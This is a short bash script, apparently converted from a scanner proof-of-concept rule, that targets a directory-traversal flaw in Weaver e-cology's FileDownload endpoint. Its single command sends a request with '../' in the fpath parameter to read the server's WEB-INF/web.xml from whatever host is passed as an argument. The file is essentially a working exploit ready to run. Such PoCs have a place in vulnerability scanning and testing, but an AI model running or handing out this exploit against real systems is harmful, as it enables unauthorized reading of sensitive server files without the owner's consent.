#!/bin/bash
# Converted from pocs\ecology-filedownload-directory-traversal.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/weaver/ln.FileDownload?fpath=../ecology/WEB-INF/web.xml"
